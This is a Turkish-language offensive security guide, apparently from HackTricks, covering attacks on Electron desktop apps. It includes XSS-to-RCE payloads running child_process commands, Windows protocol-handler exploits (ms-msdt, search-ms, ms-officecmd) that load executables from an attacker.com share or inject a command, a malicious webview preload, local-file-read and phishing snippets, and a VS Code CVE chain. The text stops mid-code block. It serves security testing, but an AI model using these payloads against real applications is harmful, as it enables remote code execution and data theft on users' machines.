# <span class="translation-source-anchor" id="electron-desktop-apps"></span>Electron Masaüstü Uygulamaları

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="introduction"></span>Giriş

Electron, ayrıcalıklı bir **Node.js** ana sürecini **Chromium** görüntüleyici süreçleriyle birleştirir. Electron bir web tarayıcısı değildir: uygulama kodu, dosya sistemi ve kabuk erişimi gibi yetenekleri bilerek kullanıma açabilir. Bu nedenle güvenilmeyen içerik yüklemek, sıradan bir web sitesine kıyasla daha sıkı bir sınır tasarımı gerektirir.<sup>[[21]](#references)</sup>

Electron uygulama kodu genellikle bir `.asar` arşivinde paketlenir. Kaynağı incelemeden önce arşivi çıkarın:

```bash
npx asar extract app.asar destfolder #Extract everything
npx asar extract-file app.asar main.js #Extract just a file
```

Uygulamanın `package.json` dosyası ana giriş noktasını belirtir. Bu dosya genellikle görüntüleyici pencereleri oluşturur ve güvenlik açısından hassas `webPreferences` ayarlarını yapar.

```json
{
  "name": "standard-notes",
  "main": "./app/index.js",
```

Electron'da iki temel süreç türü vardır:

- Ana Süreç (NodeJS'e tam erişimi vardır)
- Görüntüleyici Süreç (güvenlik nedeniyle NodeJS erişimi kısıtlanmalıdır)

![Electron Masaüstü Uygulamaları - Giriş: Görüntüleyici Süreç (güvenlik nedeniyle NodeJS erişimi kısıtlanmalıdır)](<../../images/image (182).png>)

Bir **görüntüleyici süreç** , bir dosya yükleyen tarayıcı penceresi olacaktır:<sup>[[3]](#references)</sup>

```javascript
const { BrowserWindow } = require("electron")
let win = new BrowserWindow()

//Open Renderer Process
win.loadURL(`file://path/to/index.html`)
```

**Ana süreç** , genellikle bir `BrowserWindow` oluştururken her görüntüleyici süreci yapılandırır. Güvenli ayarlar, görüntüleyicinin ele geçirilmesinin yerel kod yürütülmesine yol açma olasılığını azaltır; ancak güvenilmeyen içeriği özünde güvenli hâle getirmez.<sup>[[21]](#references)[[22]](#references)</sup>

En azından şu görüntüleyici tercihlerini inceleyin:<sup>[[22]](#references)</sup>

- **`nodeIntegration`** varsayılan olarak `false` değerindedir. Etkinleştirilmesi, görüntüleyici JavaScript'ine Node.js API'lerine erişim verir ve aynı zamanda ilgili görüntüleyicinin korumalı alanını devre dışı bırakır.
- **`contextIsolation`** varsayılan olarak `true` değerindedir. Sayfanın JavaScript bağlamını, ön yükleme betiklerinin ve Electron iç işlevlerinin kullandığı bağlamdan ayırır.
- **`preload`** için varsayılan bir yol yoktur. Yapılandırılan bir ön yükleme betiği, sayfa betiklerinden önce çalışır ve `contextBridge` aracılığıyla kapsamı dar API'leri kullanıma açabilir.
- Electron 20'den beri **`sandbox`** varsayılan olarak `true` değerindedir. Görüntüleyicinin işletim sistemi kaynaklarına erişimini kısıtlar; `nodeIntegration: true` ayarı bunu devre dışı bırakır.
- **`nodeIntegrationInWorker`** varsayılan olarak `false` değerindedir ve Web Worker'larda Node.js entegrasyonunu denetler.
- **`nodeIntegrationInSubFrames`** varsayılan olarak `false` değerindedir.
  - **`nodeIntegration`** **etkinleştirilirse**, Electron uygulaması içinde **iframe'lere yüklenen** web sayfalarında **Node.js API'lerinin** kullanılmasına olanak tanır.
  - **`nodeIntegration`** **devre dışı bırakılırsa**, ön yükleme betikleri iframe'de yüklenir.

Yapılandırma örneği:

```javascript
const mainWindowOptions = {
  title: "Discord",
  backgroundColor: getBackgroundColor(),
  width: DEFAULT_WIDTH,
  height: DEFAULT_HEIGHT,
  minWidth: MIN_WIDTH,
  minHeight: MIN_HEIGHT,
  transparent: false,
  frame: false,
  resizable: true,
  show: isVisible,
  webPreferences: {
    blinkFeatures: "EnumerateDevices,AudioOutputDevices",
    nodeIntegration: false,
    contextIsolation: false,
    sandbox: false,
    nodeIntegrationInSubFrames: false,
    preload: _path2.default.join(__dirname, "mainScreenPreload.js"),
    nativeWindowOpen: true,
    enableRemoteModule: false,
    spellcheck: true,
  },
}
```

[Buradaki](https://7as.es/electron/nodeIntegration_rce.txt) bazı **RCE yükleri** :<sup>[[7]](#references)</sup>

```html
Example Payloads (Windows):
<img
  src="x"
  onerror="alert(require('child_process').execSync('calc').toString());" />

Example Payloads (Linux & MacOS):
<img
  src="x"
  onerror="alert(require('child_process').execSync('gnome-calculator').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('/System/Applications/Calculator.app/Contents/MacOS/Calculator').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('id').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('ls -l').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('uname -a').toString());" />
```

### <span class="translation-source-anchor" id="popup-handling-in-embedded-previews"></span>Gömülü önizlemelerde açılır pencere yönetimi

Bir Electron uygulaması komut dosyası çalıştırılabilir HTML'i gömüp `window.open` yöntemine yalnızca önizlemede yama uyguladığında, yeni oluşturulan bir alt çerçeve yine de değiştirilmemiş bir açılır pencere API'sini kullanıma sunabilir. Bildirilen ChatGPT Classic istemcisinde bu çağrı, kullanıcı eylemi olmadan bir açılır pencere açtı. Bu durum istemciye özgüydü ve önizleme daha sonra düzeltildi. Korumalı alanın ön koşulları ve örnek için bkz. [alt çerçeve açılır pencere tekniği](../../pentesting-web/xss-cross-site-scripting/iframes-in-xss-and-csp.md#child-frame-popup-api-bypasses-a-patched-wrapper) <sup>[[26]](#references)</sup>Korumalı alanın ön koşulları ve örnek için.

### <span class="translation-source-anchor" id="capture-traffic"></span>Trafiği yakalama

start-main yapılandırmasını değiştirin ve aşağıdaki gibi bir proxy kullanımı ekleyin:

```javascript
"start-main": "electron ./dist/main/main.js --proxy-server=127.0.0.1:8080 --ignore-certificateerrors",
```

## <span class="translation-source-anchor" id="static-asar-to-native-boundary-tracing-with-rea"></span>REA ile statik ASAR'dan yerel koda sınır izleme

**REA** , JavaScript önyüklemesini çalıştırmadan bir ASAR dosyasını veya çıkarılmış uygulama dizinini okuyabilir. Uygulama grafiği; paket giriş noktalarını, paketlenmiş modülleri, `BrowserWindow` ve preload ayarlarını, `contextBridge` üyelerini, IPC kayıtlarını, yerel eklenti isteklerini ve kaynak haritası kimliklerini kaydeder. Bu, renderer tarafından kullanıma sunulan bir yeteneğin ayrıcalıklı bir ana süreç işleyicisine doğru izini sürmek için bir başlangıç noktası sağlar.<sup>[[23]](#references)[[24]](#references)</sup>

```bash
rea analyze-javascript-application /absolute/path/to/app.asar --json > application-evidence.json
```

Düz bir özellik dizgesi için, Evidence kaydının tamamını `application` olarak verin ve başlangıç değerini hedefte gözlemlenen bir değerle değiştirin:<sup>[[25]](#references)</sup>

```bash
node --input-type=module -e '
import { readFileSync, writeFileSync } from "node:fs";
const application = JSON.parse(readFileSync("application-evidence.json", "utf8"));
writeFileSync("trace-input.json", JSON.stringify({
  application, seed: { kind: "string", value: "search-result" }, direction: "both"
}));'
rea trace-application-feature ./trace-input.json --json
```

Aynı `trace_application_feature` iş akışı, başlangıç değeri olarak gözlemlenen düz bir API üyesini, IPC kanalını veya modülü de kabul eder. Dönen kaynak konumlarına göre elde edilen işleyici yolunu, olası doğrulama adımlarını ve yerel koda devri kontrol edin. Bir renderer `invoke` çağrısı, yalnızca aynı tam düz kanalda bulunan tekil bir `ipcMain.handle`/`handleOnce` adayıyla eşleşir; `send` için de benzer şekilde tekil bir `ipcMain.on`/`once`/`addListener` adayı gerekir. Dinamik veya yinelenen işleyiciler çözümlenmemiş olarak kalır. İstenen bir `.node` üyesi, doğrulanmış bir yerel dışa aktarım değildir; bu sonuca varabilmek için eşleşen Hopper/Ghidra Evidence kaydının aynı yapıt özetine sahip olması gerekir. Statik erişilebilirlik, yolun gerçekten çalıştırıldığını da kanıtlamaz.<sup>[[24]](#references)[[25]](#references)</sup>

Renderer ile ana süreç arasındaki güven sınırı ve işleyici doğrulaması için bkz. [IPC üzerinden Electron contextIsolation RCE](electron-contextisolation-rce-via-ipc.md).

Sağlayıcıya bağlı yerel kod incelemesi için bkz. [Tersine Mühendislik Araçları ve Temel Yöntemler](../../reversing/reversing-tools-basic-methods/#evidence-backed-native-investigation-with-rea).

## <span class="translation-source-anchor" id="electron-auto-update-attack-surface"></span>Electron otomatik güncelleme saldırı yüzeyi

Sürüm akışı bütünlüğü, geri alma, imzalı kanal karışıklığı ve hazırlama dosyalarında TOCTOU için bkz. [Electron otomatik güncelleme güven sınırları](electron-auto-update-trust-boundaries.md).

## <span class="translation-source-anchor" id="electron-local-code-injection"></span>Electron'da Yerel Kod Enjeksiyonu

Yüklü bir uygulamaya yerel yazma veya enstrümantasyon erişiminiz varsa, ASAR/ana süreç ve V8 anlık görüntüsü yolları ile işletim sistemine özgü bağlantılar için bkz. [Electron'da yerel kod enjeksiyonu ve anlık görüntü kurcalama](electron-local-code-injection-and-snapshot-tampering.md).

## <span class="translation-source-anchor" id="rce-xss--nodeintegration"></span>Uzaktan kod yürütme: XSS + nodeIntegration

**nodeIntegration** **açık** olarak ayarlanmışsa, bir web sayfasının JavaScript'i yalnızca `require()` çağrısı yaparak Node.js özelliklerini kolayca kullanabilir. Örneğin, Windows'ta calc uygulamasını çalıştırma yöntemi şöyledir:

```html
<script>
  require("child_process").exec("calc")
  // or
  top.require("child_process").exec("open /System/Applications/Calculator.app")
</script>
```

<figure><img src="../../images/image (1110).png" alt=""><figcaption></figcaption></figure>

## <span class="translation-source-anchor" id="rce-preload"></span>RCE: ön yükleme

Bu ayarda belirtilen komut dosyası, **işlemci sürecindeki diğer komut dosyalarından önce yüklenir**; bu nedenle **Node API'lerine sınırsız erişimi** vardır:

```javascript
new BrowserWindow{
  webPreferences: {
    nodeIntegration: false,
    preload: _path2.default.join(__dirname, 'perload.js'),
  }
});
```

Bu nedenle komut dosyası, sayfalara Node özelliklerini aktarabilir:

```javascript:preload.js
typeof require === "function"
window.runCalc = function () {
  require("child_process").exec("calc")
}
```

```html:index.html
<body>
  <script>
    typeof require === "undefined"
    runCalc()
  </script>
</body>
```

> [!NOTE] > **`contextIsolation` açıksa bu çalışmaz**

## <span class="translation-source-anchor" id="rce-xss--contextisolation"></span>RCE: XSS + bağlam yalıtımı

_**contextIsolation**_ , web sayfası komut dosyalarıyla Electron'ın dahili kodunun JavaScript'i arasında **ayrı bağlamlar** oluşturarak her bir kodun JavaScript yürütmesinin diğerini etkilememesini sağlar. Bu, RCE olasılığını ortadan kaldırmak için gerekli bir özelliktir.

Bağlamlar yalıtılmamışsa saldırgan şunları yapabilir:

1. **İşlemci sürecinde rastgele JavaScript yürütmek** (XSS veya harici sitelere yönlendirme)
2. Ön yükleme kodunda veya Electron'ın dahili kodunda kullanılan **yerleşik bir yöntemi kendi işleviyle değiştirmek**
3. **Üzerine yazılmış işlevin** kullanımını **tetiklemek**
4. RCE?

Yerleşik yöntemlerin üzerine yazılabileceği iki yer vardır: ön yükleme kodu veya Electron'ın dahili kodu:


{{#ref}}
electron-contextisolation-rce-via-preload-code.md
{{#endref}}


{{#ref}}
electron-contextisolation-rce-via-electron-internal-code.md
{{#endref}}


{{#ref}}
electron-contextisolation-rce-via-ipc.md
{{#endref}}

### <span class="translation-source-anchor" id="bypass-click-event"></span>Tıklama olayını atlatma

Bir bağlantıya tıkladığınızda uygulanan kısıtlamalar varsa, normal sol tıklama yerine **orta tıklama yaparak** bunları aşabilirsiniz.

```javascript
window.addEventListener('click', (e) => {
```

## <span class="translation-source-anchor" id="rce-via-shellopenexternal"></span>shell.openExternal aracılığıyla RCE

Bu örnekler hakkında daha fazla bilgi için [https://shabarkin.medium.com/1-click-rce-in-electron-applications-79b52e1fe8b8](https://shabarkin.medium.com/1-click-rce-in-electron-applications-79b52e1fe8b8) ve [https://benjamin-altpeter.de/shell-openexternal-dangers/](https://benjamin-altpeter.de/shell-openexternal-dangers/)<sup>[[8]](#references)[[9]](#references)</sup>

Bir Electron masaüstü uygulamasını dağıtırken `nodeIntegration` ve `contextIsolation` ayarlarının doğru olduğundan emin olmak çok önemlidir. Bu ayarlar uygulandığında, ana süreçten ön yükleme komut dosyalarını veya Electron'ın yerel kodunu hedefleyen **istemci tarafı uzaktan kod yürütmenin (RCE)** etkili bir şekilde önlendiği bilinmektedir.

Kullanıcı bağlantılarla etkileşime girdiğinde veya yeni pencereler açtığında, uygulamanın güvenliği ve işlevselliği açısından önemli olan belirli olay dinleyicileri tetiklenir:

```javascript
webContents.on("new-window", function (event, url, disposition, options) {}
webContents.on("will-navigate", function (event, url) {}
```

Bu dinleyiciler, kendi **iş mantığını** uygulamak için **masaüstü uygulaması tarafından geçersiz kılınır** . Uygulama, gezinilen bağlantının uygulama içinde mi yoksa harici bir web tarayıcısında mı açılması gerektiğini değerlendirir. Bu karar genellikle `openInternally` adlı bir işlev aracılığıyla verilir. Bu işlev `false` döndürürse bağlantının `shell.openExternal` işlevi kullanılarak harici olarak açılması gerektiği anlaşılır.

**Basitleştirilmiş sözde kod şöyledir:**

![https://miro.medium.com/max/1400/1*iqX26DMEr9RF7nMC1ANMAA.png](<../../images/image (261).png>)

![https://miro.medium.com/max/1400/1*ZfgVwT3X1V_UfjcKaAccag.png](<../../images/image (963).png>)

Electron JS güvenlik en iyi uygulamaları, çeşitli protokoller üzerinden RCE'ye yol açabileceğinden, güvenilmeyen içeriğin `openExternal` işleviyle kabul edilmemesini önerir. İşletim sistemleri, RCE'yi tetikleyebilecek farklı protokolleri destekler. Bu konuyla ilgili ayrıntılı örnekler ve açıklamalar için, bu güvenlik açığından yararlanabilen Windows protokolü örneklerini de içeren [bu kaynağa](https://positive.security/blog/url-open-rce#windows-10-19042) başvurabilirsiniz.<sup>[[10]](#references)</sup>

macOS'te `openExternal` işlevi, `shell.openExternal('file:///System/Applications/Calculator.app')` içindeki gibi rastgele komutlar çalıştırmak için kullanılabilir.

**Windows protokolü istismarlarına örnekler:**

```html
<script>
  window.open(
    "ms-msdt:id%20PCWDiagnostic%20%2Fmoreoptions%20false%20%2Fskip%20true%20%2Fparam%20IT_BrowseForFile%3D%22%5Cattacker.comsmb_sharemalicious_executable.exe%22%20%2Fparam%20IT_SelectProgram%3D%22NotListed%22%20%2Fparam%20IT_AutoTroubleshoot%3D%22ts_AUTO%22"
  )
</script>

<script>
  window.open(
    "search-ms:query=malicious_executable.exe&crumb=location:%5C%5Cattacker.com%5Csmb_share%5Ctools&displayname=Important%20update"
  )
</script>

<script>
  window.open(
    "ms-officecmd:%7B%22id%22:3,%22LocalProviders.LaunchOfficeAppForResult%22:%7B%22details%22:%7B%22appId%22:5,%22name%22:%22Teams%22,%22discovered%22:%7B%22command%22:%22teams.exe%22,%22uri%22:%22msteams%22%7D%7D,%22filename%22:%22a:/b/%2520--disable-gpu-sandbox%2520--gpu-launcher=%22C:%5CWindows%5CSystem32%5Ccmd%2520/c%2520ping%252016843009%2520&&%2520%22%22%7D%7D"
  )
</script>
```

## <span class="translation-source-anchor" id="rce-webviewtag--vulnerable-preload-ipc--shellopenexternal"></span>RCE: webviewTag + güvenlik açığı bulunan preload IPC + shell.openExternal

Bu güvenlik açığı **[bu raporda](https://flatt.tech/research/posts/escaping-electron-isolation-with-obsolete-feature/)** bulunabilir.<sup>[[11]](#references)</sup>

**webviewTag** , **NodeJS** 'in **renderer sürecinde** kullanılmasına izin veren **kullanımdan kaldırılmış bir özelliktir** ve ön yükleme bağlamında aşağıdaki gibi bir komut dosyasının yüklenmesine izin verdiğinden devre dışı bırakılmalıdır:

```xml
<webview src="https://example.com/" preload="file://malicious.example/test.js"></webview>
```

Dolayısıyla rastgele bir sayfa yüklemeyi başaran bir saldırgan, bu etiketi **rastgele bir preload betiği yüklemek** için kullanabilir.

Ardından bu preload betiği, RCE elde etmek için **güvenlik açığı bulunan bir IPC hizmetini (`skype-new-window`)** çağırmak üzere kötüye kullanıldı; bu hizmet de **`shell.openExternal`** çağrısı yapıyordu:

```javascript
(async() => {
    const { ipcRenderer } = require("electron");
    await ipcRenderer.invoke("skype-new-window", "https://example.com/EXECUTABLE_PATH");
    setTimeout(async () => {
        const username = process.execPath.match(/C:\\Users\\([^\\]+)/);
        await ipcRenderer.invoke("skype-new-window", `file:///C:/Users/${username[1]}/Downloads/EXECUTABLE_NAME`);
    }, 5000);
})();
```

## <span class="translation-source-anchor" id="reading-internal-files-xss--contextisolation"></span>Dahili Dosyaları Okuma: XSS + contextIsolation

**`contextIsolation` özelliğini devre dışı bırakmak, dahili dosyaları okumak ve dışarı sızdırmak için `<webview>` etiketlerinin kullanılmasını sağlar**; bu, `<iframe>` kullanımına benzer. Verilen bir örnek, dahili dosyaların içeriğini okumak için bu güvenlik açığından nasıl yararlanılabileceğini gösteriyor:<sup>[[2]](#references)</sup>

![RCE: webviewTag + güvenlik açığı bulunan preload IPC + shell.openExternal - Dahili Dosyaları Okuma: XSS + contextIsolation: contextIsolation özelliğini devre dışı bırakmak, ... için kullanılan etiketlerin kullanımını sağlar](<../../images/1 u1jdRYuWAEVwJmf_F2ttJg (1).png>)

Ayrıca, bir Electron masaüstü uygulamasındaki kritik bir yerel dosya okuma güvenlik açığını ortaya koyan, **bir dahili dosyayı okumak** için başka bir yöntem daha paylaşılmıştır. Bu yöntemde, uygulamadan yararlanmak ve verileri dışarı sızdırmak için bir betik enjekte edilir:

```html
<br /><br /><br /><br />
<h1>
  pwn<br />
  <iframe onload="j()" src="/etc/hosts">xssxsxxsxs</iframe>
  <script type="text/javascript">
    function j() {
      alert(
        "pwned contents of /etc/hosts :\n\n " +
          frames[0].document.body.innerText
      )
    }
  </script>
</h1>
```

## <span class="translation-source-anchor" id="rce-xss--old-chromium"></span>**RCE: XSS + Eski Chromium**

Uygulamayla birlikte gelen **Chromium** sürümü eskiyse ve bilinen güvenlik açıklarına sahipse, bu açıkları kullanarak XSS'i RCE'ye dönüştürmek mümkün olabilir.<sup>[[20]](#references)</sup>\
Bir örneği şu **incelemede** görebilirsiniz: [https://blog.electrovolt.io/posts/discord-rce/](https://blog.electrovolt.io/posts/discord-rce/)<sup>[[12]](#references)</sup>

## <span class="translation-source-anchor" id="xss-phishing-via-internal-url-regex-bypass"></span>**Dahili URL regex atlamasıyla XSS kimlik avı**

XSS bulur ancak **RCE'yi tetikleyemez veya dahili dosyaları çalamazsanız**, yine de **kimlik avı yoluyla kimlik bilgilerini çalmayı** deneyebilirsiniz.<sup>[[1]](#references)</sup>

Öncelikle, yeni bir URL açıldığında ne olduğunu belirlemek için ön uç kodunu inceleyin:

```javascript
webContents.on("new-window", function (event, url, disposition, options) {} // opens the custom openInternally function (it is declared below)
webContents.on("will-navigate", function (event, url) {}                    // opens the custom openInternally function (it is declared below)
```

**`openInternally`** çağrısı, bir platform bağlantısının **masaüstü penceresinde** mi yoksa üçüncü taraf bir kaynağın sistem tarayıcısında mı açılacağını belirler.

İşlevin URL izin listesi regex'i atlatılabiliyorsa (örneğin, ana makine adındaki noktalar kaçışlanmadığı için), saldırgan XSS'den yararlanarak saldırganın denetimindeki bir altyapıda ikna edici bir kimlik bilgisi istemi açabilir:

```html
<script>
  window.open("<http://subdomainagoogleq.com/index.html>")
</script>
```

## <span class="translation-source-anchor" id="file-protocol"></span>`file://` Protokolü

[Electron güvenlik kılavuzunda](https://www.electronjs.org/docs/latest/tutorial/security#18-avoid-usage-of-the-file-protocol-and-prefer-usage-of-custom-protocols) belirtildiği gibi, **`file://`** üzerinde çalışan sayfalar geniş kapsamlı dosya erişimine sahiptir. Sonuç olarak, **XSS kullanılarak kullanıcının makinesinden rastgele dosyalar yüklenebilir** . Doğru tasarlanmış bir **özel protokol** , erişimi belirli bir dosya kümesiyle sınırlayabilir.<sup>[[21]](#references)</sup>

Masaüstü asistanı önizlemelerinde çalışan bağlamındaki dosya kapsamı kısıtlamasını aşmanın farklı bir yolu için [AI asistanı gömülü tarayıcı güven sınırları](../../AI/AI-Embedded-Browser-Trust-Boundaries.md#worker-context-bypass-of-a-local-previews-file-scope) başlıklı yazıya bakın.

## <span class="translation-source-anchor" id="remote-module"></span>Remote modülü

Electron Remote modülü, **renderer süreçlerinin main süreç API'lerine erişmesine** olanak tanıyarak bir Electron uygulaması içindeki iletişimi kolaylaştırır. Ancak bu modülü etkinleştirmek önemli güvenlik riskleri doğurur. Uygulamanın saldırı yüzeyini genişleterek onu siteler arası komut dosyası çalıştırma (XSS) saldırıları gibi güvenlik açıklarına karşı daha savunmasız hâle getirir.

> [!TIP]
>  **remote** modülü, main süreçteki bazı API'leri renderer süreçlerine sunsa da, yalnızca bileşenleri kötüye kullanarak RCE elde etmek pek kolay değildir. Ancak bileşenler hassas bilgileri açığa çıkarabilir.

> [!WARNING]
>  Hâlâ remote modülünü kullanan birçok uygulamada, renderer sürecinde **NodeIntegration'ın etkinleştirilmesi gerekir** ; bu da **ciddi bir güvenlik riskidir**.

Electron'ın yerleşik `remote` modülü kullanımdan kaldırıldı ve ardından silindi; aynı modeli kullanmaya ihtiyaç duyan uygulamalar ayrı `@electron/remote` paketini kullanabilir. Güvenlik ve performans üzerindeki etkileri nedeniyle, güvenilmeyen renderer süreçlerine remote tarzı yetenekler sunmaktan kaçının.

`@electron/remote` için önce **main süreçte başlatılması** gerekir:

```javascript
const remoteMain = require('@electron/remote/main')
remoteMain.initialize()
[...]
function createMainWindow() {
  mainWindow = new BrowserWindow({
  [...]
  })
  remoteMain.enable(mainWindow.webContents)
```

Ardından renderer süreci modülden nesneleri içe aktarabilir:

```javascript
import { dialog, getCurrentWindow } from '@electron/remote'
```

**[Blog yazısı](https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html)** , remote modülündeki **`app`** nesnesinin sunduğu bazı ilginç **işlevleri** açıklıyor:<sup>[[6]](#references)</sup>

- **`app.relaunch([options])`**  
   - Uygulamayı, geçerli örneği **sonlandırıp** yeni bir örnek **başlatarak** **yeniden başlatır** . **Uygulama güncellemeleri** veya önemli **durum değişiklikleri** için kullanışlıdır.
- **`app.setAppLogsPath([path])`**  
   - **Uygulama günlüklerini** depolamak için bir dizin **tanımlar** veya **oluşturur** . Günlükler, **`app.getPath()`** veya **`app.setPath(pathName, newPath)`** kullanılarak **alınabilir** veya **değiştirilebilir** .
- **`app.setAsDefaultProtocolClient(protocol[, path, args])`**  
   - Geçerli yürütülebilir dosyayı belirtilen bir **protokol** için **varsayılan işleyici** olarak **kaydeder** . Gerekirse **özel bir yol** ve **bağımsız değişkenler** belirtebilirsiniz.
- **`app.setUserTasks(tasks)`**  
   - (Windows'ta) **Jump List** 'in **Görevler kategorisine** görevler **ekler** . Her görev, uygulamanın nasıl **başlatılacağını** veya hangi **bağımsız değişkenlerin** iletileceğini denetleyebilir.
- **`app.importCertificate(options, callback)`**  
   - Bir **PKCS#12 sertifikasını** sistemin **sertifika deposuna** **aktarır** (yalnızca Linux'ta). Sonucu işlemek için bir **geri çağırma işlevi** kullanılabilir.
- **`app.moveToApplicationsFolder([options])`**  
   - Uygulamayı **Uygulamalar klasörüne** **taşır** (macOS'ta). Mac kullanıcıları için **standart bir kurulum** yapılmasına yardımcı olur.
- **`app.setJumpList(categories)`**  
   - **Windows**'ta **özel bir Jump List** **ayarlar** veya **kaldırır** . Kullanıcıya görevlerin nasıl görüneceğini düzenlemek için **kategoriler** belirtebilirsiniz.
- **`app.setLoginItemSettings(settings)`**  
   - **Oturum açıldığında** bu sırada başlatılacak **yürütülebilir dosyaları** ve bunların **seçeneklerini** **yapılandırır** (yalnızca macOS ve Windows).
  
Example:

```javascript
Native.app.relaunch({args: [], execPath: "/System/Applications/Calculator.app/Contents/MacOS/Calculator"});
Native.app.exit()
```

## <span class="translation-source-anchor" id="systempreferences-module"></span>systemPreferences modülü

Electron'da sistem tercihlerine erişmek ve **sistem olayları yayınlamak** için kullanılan **birincil API** . **subscribeNotification**, **subscribeWorkspaceNotification**, **getUserDefault** ve **setUserDefault** gibi yöntemlerin tümü bu modülün **parçasıdır** .

**Örnek kullanım:**

```javascript
const { systemPreferences } = require('electron');

// Subscribe to a specific notification
systemPreferences.subscribeNotification('MyCustomNotification', (event, userInfo) => {
  console.log('Received custom notification:', userInfo);
});

// Get a user default key from macOS
const recentPlaces = systemPreferences.getUserDefault('NSNavRecentPlaces', 'array');
console.log('Recent Places:', recentPlaces);
```

### <span class="translation-source-anchor" id="subscribenotification--subscribeworkspacenotification"></span>**Bildirimlere abone ol / çalışma alanı bildirimlerine abone ol**

* NSDistributedNotificationCenter'ı kullanarak **yerel macOS bildirimlerini** **dinler** .  
* **macOS Catalina** öncesinde, CFNotificationCenterAddObserver'a **nil** ileterek dağıtılmış bildirimlerin **tümünü** izleyebilirdiniz.  
* **Catalina / Big Sur** sonrasında, sandbox'lı uygulamalar hâlâ **birçok olaya** **abone olabilir** (örneğin **ekranın kilitlenmesi/açılması**, **birimlerin bağlanması**, **ağ etkinliği** vb.) bildirimleri **adlarına göre** kaydederek.

### <span class="translation-source-anchor" id="getuserdefault--setuserdefault"></span>**Kullanıcı varsayılanını al / kullanıcı varsayılanını ayarla**

* macOS'te **uygulama** veya **genel** tercihleri depolayan **NSUserDefaults** ile **arayüz oluşturur** .
    
* **getUserDefault** , **son kullanılan dosya konumları** veya **kullanıcının coğrafi konumu** gibi hassas bilgileri **alabilir** .
    
* **setUserDefault** , bu tercihleri **değiştirerek** bir uygulamanın **yapılandırmasını** etkileyebilir.
    
* **Eski Electron sürümlerinde** (v8.3.0 öncesi), NSUserDefaults'ın yalnızca **standart paketi** **erişilebilirdi**.

## Shell.showItemInFolder

Bu işlev, belirtilen dosyayı bir dosya yöneticisinde gösterir. Etkilenen platform ve sürümlerde bu etkileşim **dosyayı otomatik olarak çalıştırabilirdi**.

Daha fazla bilgi için bkz. [https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html](https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html)<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="content-security-policy"></span>İçerik Güvenliği Politikası

Electron uygulamalarında **XSS saldırılarını önlemek** için bir **İçerik Güvenliği Politikası (CSP)** bulunmalıdır. **CSP** , tarayıcıda **güvenilmeyen kodun** **çalıştırılmasını** **önlemeye** yardımcı olan bir **güvenlik standardıdır** .

Genellikle **`main.js`** dosyasında veya CSP'nin bir **meta etiketi** içinde yer aldığı **`index.html`** şablonunda **yapılandırılır** .

Daha fazla bilgi için:


{{#ref}}
../../pentesting-web/content-security-policy-csp-bypass/README.md
{{#endref}}


## <span class="translation-source-anchor" id="rce-webview-csp--postmessage-trust--local-file-loading-vs-code-163"></span>RCE: Webview CSP + postMessage güveni + yerel dosya yükleme (VS Code 1.63)

Bu gerçek dünyadaki saldırı zinciri Visual Studio Code 1.63'ü (CVE-2021-43908) etkiledi ve CSP, postMessage ve şema işleyicileri yanlış yapılandırıldığında webview'daki tek bir Markdown kaynaklı XSS açığının tam RCE'ye nasıl yükseltilebildiğini gösteriyor. Herkese açık PoC: https://github.com/Sudistark/vscode-rce-electrovolt<sup>[[13]](#references)</sup>

Saldırı zincirine genel bakış
- Webview CSP'si üzerinden ilk XSS: Oluşturulan CSP, `style-src 'self' 'unsafe-inline'` içeriyordu; böylece `vscode-webview://` bağlamında satır içi/stil tabanlı enjeksiyona izin veriliyordu. Yük, hedef webview'ın extensionId değerini dışarı sızdırmak için `/stealID` adresine sinyal gönderiyordu.
- Hedef webview URL'sini oluşturma: Sızdırılan kimlik kullanılarak `vscode-webview://<extensionId>/.../<publicUrl>` oluşturulur.
- postMessage güveni üzerinden ikinci XSS: Dış webview, `window.postMessage` öğesine katı kaynak/tür denetimleri olmaksızın güveniyor ve `allowScripts: true` ile saldırganın HTML'sini yüklüyordu.
- Şema/yol yeniden yazımıyla yerel dosya yükleme: Yük, `file:///...` adresini `vscode-file://vscode-app/...` olarak yeniden yazıyor ve `exploit.md` yerine `RCE.html` koyuyordu; ayrıcalıklı bir yerel kaynağı yüklemek için zayıf yol doğrulamasından yararlanıyordu.
- Node'un etkin olduğu bağlamda RCE: Yüklenen HTML, Node API'lerinin kullanılabildiği bir ortamda çalışarak işletim sistemi komutlarının yürütülmesini sağlıyordu.

Son bağlamda örnek RCE ilkeli
```js
// RCE.html (executed in a Node-enabled webview context)
require('child_process').exec('calc.exe');            // Windows
require('child_process').exec('/System/Applications/Calculator.app'); // macOS
```

postMessage güven sorunları hakkında ilgili okumalar:

{{#ref}}
../../pentesting-web/postmessage-vulnerabilities/README.md
{{#endref}}

## <span class="translation-source-anchor" id="vs-code--githubdev-synthetic-webview-shortcuts--declarative-extension-command-bridges"></span>VS Code / github.dev: sentetik webview kısayolları + bildirimsel uzantı komutu köprüleri

Webview güven sınırının aşılması yerine VS Code uzantısının yüklenmesi ve `activate()` işlevinin çalıştırılması için [VS Code uzantısı bırakma-paylaşma yoluyla kod yürütme](../vscode-extension-abuse.md) başlığına bakın.

Haziran 2026'da farklı bir VS Code webview kaçış sınıfı ortaya çıktı: Webview ön yükleyicisi `keydown` verilerini ana workbench'e ilettiği ve ana workbench bunları gerçek kullanıcı girdisi olarak işlediği için **notebook/önizleme webview'ındaki güvenilmeyen JavaScript, ayrıcalıklı genel kısayollar üretebiliyordu** .<sup>[[14]](#references)</sup>

Bu, proje denetimindeki içeriğin ayrıcalıklı düzenleyici özelliklerine ulaştığı IDE güven sınırı saldırılarının daha geniş tarihinin bir parçasıdır.<sup>[[19]](#references)</sup>

### <span class="translation-source-anchor" id="boundary-failure"></span>Sınır ihlali

Çapraz kaynaklı/kum havuzuna alınmış bir webview, saldırganın denetimindeki klavye alanlarını (`key`, `code`, `keyCode`, değiştiriciler, `repeat`) **`event.isTrusted` denetimi yapmadan** ayrıcalıklı bir `postMessage`/message-port köprüsüne kopyalarsa, webview içindeki JavaScript, workbench kısayollarını şu yollarla çalıştırabilir:<sup>[[14]](#references)[[15]](#references)</sup>

```javascript
window.dispatchEvent(
  new KeyboardEvent("keydown", {
